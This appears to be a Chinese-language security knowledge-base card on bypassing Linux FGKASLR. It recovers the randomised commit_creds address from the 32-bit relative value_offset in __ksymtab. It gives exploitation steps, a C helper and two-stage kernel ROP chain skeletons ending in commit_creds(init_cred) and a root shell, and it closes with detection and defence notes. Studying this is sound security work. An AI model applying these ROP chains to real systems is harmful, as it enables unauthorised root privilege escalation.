---
id: binary-pwn-kernel-fgkaslr-ksymtab-kernel-symbol-value-offset-recovery
title: FGKASLR 绕过：用 __ksymtab 中 kernel_symbol.value_offset 的 32 位相对偏移复原被函数粒度随机化的 commit_creds 地址
type: scenario
domain: binary
path: binary/pwn/kernel
technique: fgkaslr-bypass-ksymtab-kernel-symbol-value-offset
tags:
- kernel
- pwn
- fgkaslr
- kaslr
- ksymtab
- kernel-symbol
- kernel-rop
- mitigation-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1155
  verified_at: '2026-12-13T12:39:22+08:00'
  notes: 已对照原文与39张图片核对：调试示例条目 0xffffffff81f85198 + value_offset 0xff4dd048 - 2^32 = IO_APIC_get_PCI_irq_vector 与图一致，name_offset 指向符号名验证成立，两阶段 ROP 读取 ksymtab 偏移后返回用户态计算 commit_creds 与原文 EXP 吻合；已修正一句话结论中 kallsyms 相关表述；未复测。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-fgkaslr-ksymtab-kernel-symbol-value-offset-recovery/
draft: false
kb_aliases:
- FGKASLR
- 函数粒度 KASLR
- __ksymtab
- kernel_symbol
- value_offset
- 符号表偏移还原函数地址
- ksymtab 绕过 KASLR
---

## 一句话结论

FGKASLR 以函数粒度打乱内核代码布局后，函数相对内核基址的偏移不再固定，无法再用 `基址 + 固定偏移` 直接取 `commit_creds` 等函数地址；但导出函数的 `__ksymtab_<name>` 条目相对内核基址的偏移仍固定，条目内 `struct kernel_symbol` 的 32 位有符号 `value_offset` 是相对该字段自身地址的 PC-relative 偏移。用 kernel ROP 读出 `__ksymtab_commit_creds` 的 `value_offset`（或直接静态计算），按 `符号地址 = 条目地址 + (int32)value_offset`（无符号读出且最高位为 1 时再减 `2^32`）即可在运行时复原 `commit_creds` 等被随机化函数地址，继续完成提权链。

## 原理

- **FGKASLR**：KASLR 的加强版，按函数粒度重排内核代码——原本同处 `.text` 的函数被拆进 `.text.<func>` 等不同 section 并随机排序，启动时再整体随机化基址。因此 vmlinux 中函数之间的相对偏移在运行时不再固定，直接 `基址 + 固定偏移` 取 `commit_creds` 会失败。
- **__ksymtab 条目布局**：x86-64 现代内核开启 `CONFIG_HAVE_ARCH_PREL32_RELOCATIONS` 时，
  `struct kernel_symbol { int value_offset; int name_offset; int namespace_offset; };`
  三个字段都是相对各自字段地址的 32 位 PC-relative 偏移：`符号地址 = (unsigned long)&sym->value_offset + sym->value_offset`；名字地址 = `(unsigned long)&sym->name_offset + sym->name_offset`；命名空间同理。导出函数的 `__ksymtab_<name>` 条目位于 `__start___ksymtab` 与 `__stop___ksymtab` 之间。
- **为什么能绕 FGKASLR**：`__ksymtab` 段本身不参与函数粒度随机化，`__ksymtab_commit_creds` 相对内核基址的偏移在 vmlinux 中是固定的；只有它指向的 `commit_creds` 函数体被随机化。于是“已知基址 → 取条目 → 读 32 位偏移 → 加回条目地址”就能恢复函数真实地址。
- **符号计算细节**：`value_offset` 是 `int`。若按无符号 32 位读出且最高位为 1（即负偏移），计算结果要减去 `2^32`。原文调试示例：条目 `0xffffffff81f85198`，`value_offset = 0xff4dd048`，`0xffffffff81f85198 + 0xff4dd048 = 0x1814621e0`，减 `0x100000000` 得 `0xffffffff814621e0`，与 kallsyms 中 `IO_APIC_get_PCI_irq_vector` 一致；同一调试中还验证了 `name_offset`（条目 +4 + name_offset）指向符号名字符串。
- **运行期读取流程（ROP 两阶段）**：在拿到内核基址和 RIP 控制后，第一阶段 ROP 用 `pop rax; ret` 装入 `__ksymtab_commit_creds` 地址，再用 `mov rax, qword ptr [rax]; pop rbp; ret` 把条目里的 32 位 `value_offset` 读进 `rax`，随后经 KPTI trampoline 返回用户态的处理函数；用户态把 `rax & 0xffffffff` 按上述公式换算成 `commit_creds`，构造第二阶段 ROP（`commit_creds(init_cred)` 等）再次触发溢出完成提权。
- **也可以在 ROP 内完成**：若存在 `movsxd rax, dword ptr [rax]` / `cdqe` + `add rax, rdi` 一类 gadget，可直接在内核态算完符号地址，省去返回用户态的一步；文章采用两阶段是为了利用现成的 `mov rax,[rax]` gadget。
- **条目定位**：若不知道 `__ksymtab_<name>` 的直接偏移，可按 `__start___ksymtab`/`__stop___ksymtab` 遍历条目（`kernel/module.c` 的 `each_symbol_section` 正是遍历 `struct symsearch arr[]` 的各段），用 `name_offset` 取出名字字符串比对，从而在无 kallsyms 时也能定位目标符号条目。

## 触发条件

- 目标内核启用 FGKASLR（`CONFIG_FG_KASLR`），且 `commit_creds` 等目标函数相对 vmlinux 的固定偏移不再可靠；KASLR 通常同时开启。
- 攻击者已有一处可控内核 RIP/栈溢出的原语，并能构造 kernel ROP（通常还需先泄露 canary）。
- 已泄露内核基址（栈泄漏、dmesg、其它信息泄露），从而能算出 `__ksymtab_commit_creds` 的运行时地址（其偏移在 vmlinux 中固定）。
- 可用 `pop rax; ret` 与 `mov rax, [rax]; pop rbp; ret`（或等价取数 gadget）；若走两阶段，还需能带 `rax` 返回用户态的返回路径（如 KPTI trampoline + 用户态处理函数）。
- 目标函数在 `__ksymtab` 中有导出条目（`commit_creds`、`prepare_kernel_cred` 等被模块使用的符号都有）。

## 利用步骤

1. 从 vmlinux 取 `__ksymtab_commit_creds` 相对基址的偏移与 `struct kernel_symbol` 布局（确认是 `int` 偏移模型），并确认目标函数条目存在；可先用静态偏移在本地内核上验证 `条目 + value_offset` 能对上 kallsyms。
2. 泄露内核基址，计算 `__ksymtab_commit_creds` 运行时地址与所需 gadget 地址（`pop rax; ret`、`mov rax,[rax]; pop rbp; ret`、KPTI trampoline、`pop rdi; ret`）。
3. 第一阶段 ROP：`pop rax; ret` → `__ksymtab_commit_creds`；`mov rax, [rax]; pop rbp; ret` → `rax=value_offset`；链尾走 KPTI trampoline 返回用户态处理函数（保留 `rax`）。
4. 用户态处理函数：`off = rax & 0xffffffff`；若 `off` 最高位为 1 则 `off -= 0x100000000`；`commit_creds = __ksymtab_commit_creds + off`。按需同样恢复 `prepare_kernel_cred` 等符号。
5. 构造第二阶段 ROP：`pop rdi; init_cred; commit_creds; KPTI trampoline; iret 帧; get_shell`，再次触发溢出，返回用户态执行 shell 验证 uid=0。

## PoC

```c
/* 原文调试验证过的地址换算（示意，需按目标 vmlinux 重算）：
   entry = 0xffffffff81f85198  (__ksymtab_IO_APIC_get_PCI_irq_vector)
   value_offset = 0xff4dd048
   func = entry + value_offset - 0x100000000 = 0xffffffff814621e0 */
static unsigned long ksym_addr(unsigned long entry, unsigned int raw32) {
    long off = (int)raw32;              /* 32 位有符号相对偏移 */
    return entry + off;
}

/* 第一阶段 ROP 骨架 */
unsigned long rop1[] = {
    pop_rax_ret,  __ksymtab_commit_creds,
    mov_rax_ptr_rax_pop_rbp_ret, 0,
    swapgs_restore_regs_and_return_to_usermode, 0, 0,
    (unsigned long)stage2_handler,      /* 用户态：用一个全局变量接住 rax 亦可 */
    user_cs, user_rflags, user_sp, user_ss,
};

/* 第二阶段 ROP 骨架（stage2_handler 内计算 commit_creds 后重写并再次触发） */
unsigned long rop2[] = {
    pop_rdi_ret, init_cred,
    commit_creds,
    swapgs_restore_regs_and_return_to_usermode, 0, 0,
    (unsigned long)get_shell,
    user_cs, user_rflags, user_sp, user_ss,
};
```

原文实现中第一阶段链尾直接返回用户态函数 `get_commit_credsAddr`，由它读取 `rax` 中的偏移、计算 `commit_creds = raw_offset - 0x100000000 + __ksymtab_commit_creds`，再写出第二阶段 ROP 触发第二次溢出；PoC 未在本机复跑，地址与寄存器传递方式需按目标内核与 gadget 调整。

## 变体与关联

- 变体：不返回用户态，改用 `movsxd`/`cdqe` + `add` 类 gadget 在 ROP 内直接算符号地址。
- 变体：用 `__ksymtab` 的 `name_offset`（条目 +4 + name_offset）在 `__start___ksymtab`～`__stop___ksymtab` 范围扫描比对名字，在无 kallsyms/kptr_restrict 时定位任意导出符号。
- 变体：`prepare_kernel_cred`、`kallsyms_lookup_name`（若导出）等同理；数据符号（如 `init_cred`）不在 `__ksymtab`，需另找泄漏或偏移。
- 关联：[[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]（两阶段返回用户态用的 trampoline）、[[binary-pwn-kernel-ret2dir-physmap-spray-rop-commit-creds]]、[[binary-pwn-kernel-core-stack-overflow-rop]]、[[binary-pwn-kernel-ioctl-maxbuffer-stack-read-leak-rop-commit-creds]]（同类 kernel ROP 提权骨架，本卡的差异是用 ksymtab 偏移解决函数粒度随机化）。
- 边界：内核未开启 FGKASLR 时可直接用固定偏移；关闭 `CONFIG_HAVE_ARCH_PREL32_RELOCATIONS` 的老内核 `kernel_symbol` 是绝对地址（`unsigned long value`）布局，换算方式不同；`__ksymtab` 中无目标符号或 gadget 缺失时该法不可用。

## 检测与防御

- 检测：内核 ROP 的目标地址落在 `__ksymtab`/`__ksymtab_strings` 段、随后出现读取 32 位偏移并跳转到原 vmlinux 固定偏移之外的函数体；异常栈回溯中出现 ksymtab 地址作为 `pop rax` 的操作数。
- 防御：保持 FGKASLR + KASLR 开启并设 `kptr_restrict`、限制 dmesg/kallsyms；修复栈溢出与信息泄露，消除 RIP 控制原语；编译期减少可用的 `pop rax`/`mov rax,[rax]` 组合或通过 CFI/细粒度随机化提高定位成本；`__ksymtab` 为模块机制所需无法简单隐藏，防护重点是阻止攻击者获得内核 RIP 与基址。
